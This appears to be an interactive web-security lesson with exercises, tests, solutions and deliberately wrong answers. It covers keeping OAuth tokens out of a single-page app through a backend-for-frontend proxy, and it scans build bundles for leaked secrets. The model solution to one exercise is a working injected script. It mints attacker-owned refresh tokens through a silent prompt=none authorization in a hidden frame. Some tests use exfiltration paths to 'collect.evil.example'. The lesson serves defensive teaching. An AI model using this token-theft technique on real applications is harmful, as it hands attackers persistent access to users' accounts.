---
title: Keep the tokens out of the page
minutes: 45
goal: Sort attackers by what they can carry away, prove that better storage does not save a public client, build the BFF route that replaces it, and stop a secret from shipping in the bundle.
---
Maya's prototype works, and its tokens sit in localStorage. Two proposals are on the table: hide the tokens better inside the page, or take them out of the page. You will test the first proposal against an injected script, and then build the second.

Everything runs against a small simulated browser, identity provider and API. Nothing leaves this page.

## sort | carry | Who leaves with a credential?
see: storage

Use WorkSphere's Stage 3 settings: refresh tokens live 30 days and do not rotate, and access tokens live 15 minutes. Put each case where it belongs.

item: A script injected into a page that keeps its tokens in localStorage || Leaves with a credential || One line of code copies a refresh token that works from anywhere for up to 30 days.
item: A script injected into a page of the BFF version || Acts only through the open tab || There is no token to read and the cookie is HttpOnly. The script can still call /bff/ as Dana until she closes the tab.
item: A browser extension with cookie permission, and the BFF version || Leaves with a credential || HttpOnly hides a cookie from page scripts. The extension cookie API returns it.
item: A cross-site page that Dana visits, and the SPA that sends bearer headers || Gets nothing || The browser never adds an Authorization header by itself, so there is nothing for the other site to borrow.
item: A thief who can read the browser profile on Dana's laptop, and the server-rendered version || Leaves with a credential || A persistent session cookie is on disk. It works until the session is revoked or expires.
item: A script injected into a page of the server-rendered version || Acts only through the open tab || It can read what Dana sees and submit forms as her, and it holds nothing once the tab is closed.
item: Somebody on the network path who cannot break TLS, and any of the versions || Gets nothing || The four designs differ in what the endpoint leaks, not in what the wire leaks.

hint: Ask of each case: is there something that still works from the attacker's own computer tomorrow?
why: No row of this exercise ends with "the BFF stops XSS". What the BFF changes is the first group: an injected script moves from "leaves with a credential" to "acts through the open tab". The extension and the stolen laptop stay where they were, which is why sessions still need server-side revocation.

## code | silent | Test the claim that memory is safe
see: silent

A colleague improved the prototype: the refresh token lives in a Web Worker, the access token in a closure, and localStorage is empty. "An injected script has nothing to steal." Test that claim. Write the script, `injected(tab, verifier)`.

It may use what a real one could:

- `tab.localStorage`, an object.
- `tab.app`: the app's public `clientId` and `redirectUri`, which are readable in its JavaScript.
- `await tab.hiddenFrame(url)`, which loads a URL in an invisible frame and returns the address where it ended. That address is on the app's own origin, so the page may read it.
- `await redeem(form)`, a POST to the identity provider's token endpoint from Eve's machine. `s256(text)` is given too.

Start a new sign-in at `https://id.worksphere.example/authorize` with `response_type`, `client_id`, `redirect_uri`, `scope`, `prompt=none`, `code_challenge` and `code_challenge_method`, using the `verifier` you were handed. The scope is `openid offline_access projects:read`. Return the token response, or `null` when no tokens came out.

```ts setup
type Reply = { access_token?: string; refresh_token?: string; error?: string };
const s256 = async (text: string) => {
  const hash = new Uint8Array(await crypto.subtle.digest('SHA-256', new TextEncoder().encode(text)));
  return btoa(String.fromCharCode(...hash)).replace(/\+/g, '-').replace(/\//g, '_').replace(/=+$/, '');
};
const CALLBACK = { 'ws-board': 'https://app.worksphere.example/board/callback', 'ws-web': 'https://app.worksphere.example/auth/callback' };
const codes = new Map<string, { client: string; challenge: string; back: string }>();
let issued = 0;
class Tab {
  localStorage: Record<string, string> = {};
  app: { clientId: keyof typeof CALLBACK; redirectUri: string };
  // cookieInFrame: does this browser send the identity provider's cookie in a frame?
  constructor(clientId: keyof typeof CALLBACK, private cookieInFrame = true) { this.app = { clientId, redirectUri: CALLBACK[clientId] }; }
  async hiddenFrame(address: string): Promise<string> {
    const url = new URL(address);
    const q = (name: string) => url.searchParams.get(name) ?? '';
    if (url.origin + url.pathname !== 'https://id.worksphere.example/authorize') throw new Error(`the frame loaded ${url.origin}${url.pathname}, which is not the authorization endpoint`);
    if (!Object.values(CALLBACK).includes(q('redirect_uri'))) throw new Error('the identity provider shows an error page: this redirect_uri is not registered');
    const back = (params: Record<string, string>) => `${q('redirect_uri')}?${new URLSearchParams(params)}`;
    if (q('prompt') !== 'none') return back({ error: 'interaction_required' });
    if (q('response_type') !== 'code' || q('code_challenge_method') !== 'S256' || !q('code_challenge')) return back({ error: 'invalid_request' });
    if (!this.cookieInFrame) return back({ error: 'login_required' });
    const code = `code-${(issued += 1)}`;
    codes.set(code, { client: q('client_id'), challenge: q('code_challenge'), back: q('redirect_uri') });
    return back({ code, iss: 'https://id.worksphere.example' });
  }
}
async function redeem(form: Record<string, string>): Promise<Reply> {
  const saved = codes.get(form.code);
  codes.delete(form.code);
  if (form.client_id === 'ws-web') return { error: 'invalid_client' }; // confidential: only its private key will do
  if (form.grant_type !== 'authorization_code' || !saved || saved.client !== form.client_id || saved.back !== form.redirect_uri) return { error: 'invalid_grant' };
  if (saved.challenge !== await s256(form.code_verifier ?? '')) return { error: 'invalid_grant' };
  return { access_token: `at-for-${form.code}`, refresh_token: `rt-for-${form.code}` };
}
```

```ts starter
async function injected(tab: Tab, verifier: string): Promise<Reply | null> {
  // This stole everything from the first prototype. Storage is empty now.
  return JSON.parse(tab.localStorage.ws_tokens ?? 'null');
}
```

```ts tests
const verifier = 'EXAMPLE-verifier-made-by-the-script-0123456789';
test('nothing in storage, and the script still leaves with its own refresh token', async () => {
  const loot = await injected(new Tab('ws-board'), verifier);
  assert.match(loot?.refresh_token, /^rt-for-code-/, 'a fresh set of tokens, minted for the attacker');
});
test('where the identity provider gets no cookie in the frame, the script gets null', async () => {
  assert.equal(await injected(new Tab('ws-board', false), verifier), null, 'the frame came back with error=login_required');
});
test('against the confidential client of the BFF, the code is worth nothing', async () => {
  assert.equal(await injected(new Tab('ws-web'), verifier), null, 'the token endpoint answered invalid_client; an error is not a set of tokens');
});
```

```ts solution
async function injected(tab: Tab, verifier: string): Promise<Reply | null> {
  const { clientId, redirectUri } = tab.app;
  const url = new URL('https://id.worksphere.example/authorize');
  url.search = new URLSearchParams({
    response_type: 'code', client_id: clientId, redirect_uri: redirectUri, scope: 'openid offline_access projects:read',
    prompt: 'none', code_challenge: await s256(verifier), code_challenge_method: 'S256',
  }).toString();
  const landed = new URL(await tab.hiddenFrame(url.href));
  const code = landed.searchParams.get('code');
  if (!code) return null;
  const reply = await redeem({ grant_type: 'authorization_code', code, client_id: clientId, redirect_uri: redirectUri, code_verifier: verifier });
  return reply.access_token ? reply : null;
}
```

```ts wrong | Sends the verifier itself as the challenge
async function injected(tab: Tab, verifier: string): Promise<Reply | null> {
  const { clientId, redirectUri } = tab.app;
  const q = new URLSearchParams({ response_type: 'code', client_id: clientId, redirect_uri: redirectUri, scope: 'openid offline_access projects:read', prompt: 'none', code_challenge: verifier, code_challenge_method: 'S256' });
  const code = new URL(await tab.hiddenFrame(`https://id.worksphere.example/authorize?${q}`)).searchParams.get('code');
  if (!code) return null;
  const reply = await redeem({ grant_type: 'authorization_code', code, client_id: clientId, redirect_uri: redirectUri, code_verifier: verifier });
  return reply.access_token ? reply : null;
}
```

```ts wrong | Takes the error of the token endpoint for a success
async function injected(tab: Tab, verifier: string): Promise<Reply | null> {
  const { clientId, redirectUri } = tab.app;
  const q = new URLSearchParams({ response_type: 'code', client_id: clientId, redirect_uri: redirectUri, scope: 'openid offline_access projects:read', prompt: 'none', code_challenge: await s256(verifier), code_challenge_method: 'S256' });
  const code = new URL(await tab.hiddenFrame(`https://id.worksphere.example/authorize?${q}`)).searchParams.get('code');
  if (!code) return null;
  return redeem({ grant_type: 'authorization_code', code, client_id: clientId, redirect_uri: redirectUri, code_verifier: verifier });
}
```

hint: You ignore the app's tokens completely. This is the app's own silent renewal, started by somebody else.
hint: `new URL(address).searchParams.get('code')` reads the code. It is `null` when the identity provider sent an error instead.
hint: The form for `redeem` needs `grant_type`, `code`, `client_id`, `redirect_uri` and `code_verifier`.
why: The worker, the closure and PKCE all did their jobs, and the script still left with a refresh token of its own. PKCE proves that whoever redeems the code also started the flow, and here the attacker started it. Only the last test holds in every browser: a confidential client cannot be impersonated from inside a page.

## code | proxy | Build the route that holds the token
see: bff

Now the other proposal. The board calls `/bff/api/…` with its cookie, and your function `bff(req, deps)` calls the API. `req.path` is the part after `/bff/api/`, and header names are in lower case. The first draft below forwards whatever it is given. Make it follow these rules, in this order:

1. Answer `403` when the header `x-ws-csrf` is not `1`, or when `sec-fetch-site` is `cross-site`.
2. `await deps.tokenFor(req.headers.cookie)` returns the access token of the session, or `null`. Answer `401` for `null`.
3. Only the two entries of `ROUTES` may be forwarded, to `API` followed by the same path. `:id` stands for one or more of the characters `A-Z a-z 0-9 _`. Everything else is `404`, and nothing is sent.
4. Call `deps.send` with the method, the URL, the body, and exactly two headers: `authorization` and `content-type: application/json`.
5. Return the API's `status` and `body`, and nothing else that came back. For your own refusals the body is an empty string.

```ts setup
interface Req { method: string; path: string; headers: Record<string, string>; body?: string }
interface Upstream { method: string; url: string; headers: Record<string, string>; body?: string }
interface Deps {
  tokenFor(cookie: string | undefined): Promise<string | null>;
  send(call: Upstream): Promise<{ status: number; headers: Record<string, string>; body: string }>;
}
const API = 'https://api.worksphere.example/v1/';
const ROUTES = [
  { method: 'GET', path: 'projects/:id' },
  { method: 'PATCH', path: 'projects/:id/tasks' },
];
```

```ts starter
async function bff(req: Req, deps: Deps): Promise<{ status: number; body: string }> {
  const token = await deps.tokenFor(req.headers.cookie);
  const url = new URL(req.path, API).href;
  return deps.send({ method: req.method, url, headers: { ...req.headers, authorization: `Bearer ${token}` }, body: req.body });
}
```

```ts tests
const cookie = '__Host-ws_sid=EXAMPLE-dana';
const good = { cookie, 'x-ws-csrf': '1', 'sec-fetch-site': 'same-origin', accept: 'application/json' };
function world(answer = { status: 200, headers: { 'x-debug-token': 'EXAMPLE-token' } as Record<string, string>, body: '{"id":"p_19"}' }) {
  const sent: Upstream[] = [];
  const deps: Deps = { tokenFor: async (c) => (c === cookie ? 'EXAMPLE-token' : null), send: async (call) => { sent.push(call); return answer; } };
  return { sent, deps };
}
test('the board opens p_19: a bearer token goes up, and only the body comes down', async () => {
  const { sent, deps } = world();
  const res = await bff({ method: 'GET', path: 'projects/p_19', headers: good }, deps);
  assert.deepEqual(sent, [{ method: 'GET', url: 'https://api.worksphere.example/v1/projects/p_19', headers: { authorization: 'Bearer EXAMPLE-token', 'content-type': 'application/json' } }], 'the call to the API; the session cookie must not be in it');
  assert.deepEqual(res, { status: 200, body: '{"id":"p_19"}' }, 'the answer to the page');
});
test('moving a task forwards the body', async () => {
  const { sent, deps } = world();
  await bff({ method: 'PATCH', path: 'projects/p_19/tasks', headers: good, body: '{"task":7,"column":"done"}' }, deps);
  assert.equal(sent[0]?.body, '{"task":7,"column":"done"}');
});
test('a path cannot send the token anywhere else', async () => {
  for (const path of ['https://collect.evil.example/projects', '//collect.evil.example/x', '../admin/users', 'projects/..', 'projects/p_19/../../admin', 'projects/p_19?expand=members', 'projects/p_19%2Fmembers', 'projects/p_19/', 'projects/']) {
    const { sent, deps } = world();
    const res = await bff({ method: 'GET', path, headers: good }, deps);
    assert.equal(sent.length, 0, `${path} was forwarded to ${sent[0]?.url} with Dana's token`);
    assert.equal(res.status, 404, `status for ${path}`);
  }
});
test('each route allows only its own method', async () => {
  for (const [method, path] of [['DELETE', 'projects/p_19'], ['GET', 'projects/p_19/tasks'], ['PATCH', 'projects/p_19']]) {
    const { sent, deps } = world();
    assert.equal((await bff({ method, path, headers: good }, deps)).status, 404, `${method} ${path}`);
    assert.equal(sent.length, 0, `${method} ${path} was forwarded`);
  }
});
test('requests that another site could cause are refused before anything else happens', async () => {
  const { sent, deps } = world();
  assert.equal((await bff({ method: 'PATCH', path: 'projects/p_19/tasks', headers: { cookie } }, deps)).status, 403, 'a form cannot add the custom header');
  assert.equal((await bff({ method: 'GET', path: 'projects/p_19', headers: { ...good, 'sec-fetch-site': 'cross-site' } }, deps)).status, 403, 'the browser says the request is cross-site');
  assert.equal(sent.length, 0);
});
test('without a live session there is no token and no call', async () => {
  const { sent, deps } = world();
  assert.deepEqual(await bff({ method: 'GET', path: 'projects/p_19', headers: { ...good, cookie: '__Host-ws_sid=EXAMPLE-revoked' } }, deps), { status: 401, body: '' });
  assert.equal(sent.length, 0);
});
test('the API keeps the last word on access', async () => {
  const { deps } = world({ status: 404, headers: {}, body: '{"error":"not_found"}' });
  assert.deepEqual(await bff({ method: 'GET', path: 'projects/p_12', headers: good }, deps), { status: 404, body: '{"error":"not_found"}' });
});
```

```ts solution
function allowed(method: string, path: string): boolean {
  const parts = path.split('/');
  return ROUTES.some((route) => {
    const want = route.path.split('/');
    return route.method === method && want.length === parts.length
      && want.every((w, i) => (w === ':id' ? /^[A-Za-z0-9_]+$/.test(parts[i]) : w === parts[i]));
  });
}

async function bff(req: Req, deps: Deps): Promise<{ status: number; body: string }> {
  if (req.headers['x-ws-csrf'] !== '1' || req.headers['sec-fetch-site'] === 'cross-site') return { status: 403, body: '' };
  const token = await deps.tokenFor(req.headers.cookie);
  if (!token) return { status: 401, body: '' };
  if (!allowed(req.method, req.path)) return { status: 404, body: '' };
  const { status, body } = await deps.send({
    method: req.method, url: API + req.path, body: req.body,
    headers: { authorization: `Bearer ${token}`, 'content-type': 'application/json' },
  });
  return { status, body };
}
```

```ts wrong | Checks the host after resolving, so any API route can be reached
async function bff(req: Req, deps: Deps): Promise<{ status: number; body: string }> {
  if (req.headers['x-ws-csrf'] !== '1' || req.headers['sec-fetch-site'] === 'cross-site') return { status: 403, body: '' };
  const token = await deps.tokenFor(req.headers.cookie);
  if (!token) return { status: 401, body: '' };
  const url = new URL(req.path, API);
  if (url.origin !== new URL(API).origin || !ROUTES.some((r) => r.method === req.method)) return { status: 404, body: '' };
  const { status, body } = await deps.send({ method: req.method, url: url.href, body: req.body, headers: { authorization: `Bearer ${token}`, 'content-type': 'application/json' } });
  return { status, body };
}
```

```ts wrong | Relies on SameSite alone and skips the custom header
async function bff(req: Req, deps: Deps): Promise<{ status: number; body: string }> {
  const token = await deps.tokenFor(req.headers.cookie);
  if (!token) return { status: 401, body: '' };
  const ok = (req.method === 'GET' && /^projects\/\w+$/.test(req.path)) || (req.method === 'PATCH' && /^projects\/\w+\/tasks$/.test(req.path));
  if (!ok) return { status: 404, body: '' };
  const { status, body } = await deps.send({ method: req.method, url: API + req.path, body: req.body, headers: { authorization: `Bearer ${token}`, 'content-type': 'application/json' } });
  return { status, body };
}
```

```ts wrong | Copies the browser's headers, session cookie included, to the API
async function bff(req: Req, deps: Deps): Promise<{ status: number; body: string }> {
  if (req.headers['x-ws-csrf'] !== '1' || req.headers['sec-fetch-site'] === 'cross-site') return { status: 403, body: '' };
  const token = await deps.tokenFor(req.headers.cookie);
  if (!token) return { status: 401, body: '' };
  const ok = (req.method === 'GET' && /^projects\/\w+$/.test(req.path)) || (req.method === 'PATCH' && /^projects\/\w+\/tasks$/.test(req.path));
  if (!ok) return { status: 404, body: '' };
  const { status, body } = await deps.send({ method: req.method, url: API + req.path, body: req.body, headers: { ...req.headers, authorization: `Bearer ${token}`, 'content-type': 'application/json' } });
  return { status, body };
}
```

hint: Run `new URL('https://collect.evil.example/x', API).href` in your head, or print it. The base is ignored when the path is a full address.
hint: Split the path and the route on `/`. They match when they have the same number of parts and each part agrees, with a pattern test for `:id`.
hint: Build the header object from nothing. A list of headers to remove is never complete.
why: The draft would have sent Dana's bearer token to `collect.evil.example` because a path asked for it. That is why RFC 10017 makes the destination check a MUST. Notice also what the function does not do: it never decides whether Dana may see `p_12`. The API does, for this client and for every other one.

## code | bundle | Fail the build when a secret ships
see: nextjs

A client component used `process.env.NEXT_PUBLIC_ORBIT_CLIENT_SECRET`, and the build copied its value into the JavaScript that every visitor downloads. A reviewer missed it. Write the check that runs after every build.

`leaks(chunks, secrets)` gets the built browser files, as file name to text, and the values in the secret manager, as name to value. Return a sorted list of strings without duplicates:

- `<file>: <secret name>` when the file contains the value of that secret.
- `<file>: token` when the file contains something shaped like a signed token: `eyJ`, more Base64URL characters, a dot, Base64URL characters, a dot, Base64URL characters.

```ts setup
const BASE64URL = 'A-Za-z0-9_-'; // for use inside [ ] in a regular expression
```

```ts starter
function leaks(chunks: Record<string, string>, secrets: Record<string, string>): string[] {
  // The value is what leaks. This looks for names, and the build removes the names.
  return Object.entries(chunks).filter(([, text]) => /SECRET|KEY/.test(text)).map(([file]) => file);
}
```

```ts tests
const secrets = { ORBIT_CLIENT_SECRET: 'EXAMPLE-not-a-secret', WS_WEB_PRIVATE_KEY: 'EXAMPLE-private-key' };
test('the inlined value is found, although the variable name is gone from the file', () => {
  assert.deepEqual(leaks({ 'board.js': 'let t="EXAMPLE-not-a-secret";connect(t)' }, secrets), ['board.js: ORBIT_CLIENT_SECRET']);
});
test('public configuration does not stop the build', () => {
  const text = 'fetch("https://api.worksphere.example");/* ORBIT_CLIENT_SECRET is read on the server */const KEY="Enter"';
  assert.deepEqual(leaks({ 'nav.js': text }, secrets), [], 'a name in a comment gives nothing away');
});
test('a token pasted into the code is found, and a lone header is not a token', () => {
  assert.deepEqual(leaks({ 'debug.js': 'const T="eyJhbGciOiJFUzI1NiJ9.eyJzdWIiOiJ1XzQyIn0.EXAMPLE_sig-1"', 'help.js': 'a JWT starts with eyJ, for example eyJhbGciOiJFUzI1NiJ9' }, secrets), ['debug.js: token']);
});
test('every file and every secret is reported, once and in order', () => {
  const all = 'x="EXAMPLE-private-key";y="EXAMPLE-not-a-secret";z="EXAMPLE-private-key"';
  assert.deepEqual(leaks({ 'b.js': all, 'a.js': 'q="EXAMPLE-private-key"' }, secrets), ['a.js: WS_WEB_PRIVATE_KEY', 'b.js: ORBIT_CLIENT_SECRET', 'b.js: WS_WEB_PRIVATE_KEY']);
});
```

```ts solution
function leaks(chunks: Record<string, string>, secrets: Record<string, string>): string[] {
  const token = new RegExp(`eyJ[${BASE64URL}]+\\.[${BASE64URL}]+\\.[${BASE64URL}]+`);
  const found: string[] = [];
  for (const [file, text] of Object.entries(chunks)) {
    for (const [name, value] of Object.entries(secrets)) if (text.includes(value)) found.push(`${file}: ${name}`);
    if (token.test(text)) found.push(`${file}: token`);
  }
  return found.sort();
}
```

```ts wrong | Stops at the first secret in each file
function leaks(chunks: Record<string, string>, secrets: Record<string, string>): string[] {
  const token = /eyJ[\w-]+\.[\w-]+\.[\w-]+/;
  return Object.entries(chunks).flatMap(([file, text]) => {
    const hit = Object.entries(secrets).find(([, value]) => text.includes(value));
    return hit ? [`${file}: ${hit[0]}`] : token.test(text) ? [`${file}: token`] : [];
  }).sort();
}
```

```ts wrong | Calls anything that starts with eyJ a token
function leaks(chunks: Record<string, string>, secrets: Record<string, string>): string[] {
  return Object.entries(chunks).flatMap(([file, text]) => [
    ...Object.entries(secrets).filter(([, value]) => text.includes(value)).map(([name]) => `${file}: ${name}`),
    ...(text.includes('eyJ') ? [`${file}: token`] : []),
  ]).sort();
}
```

hint: `text.includes(value)` answers the first question. Loop over every secret for every file.
hint: In a regular expression, a dot must be escaped, and `[A-Za-z0-9_-]+` means one or more Base64URL characters.
why: When this check fires, two jobs follow. Rotate the secret, because the old bundle stays in browser and CDN caches and its value is public from now on. And move the code to a server-only module before the next build, or that build publishes the new value too.
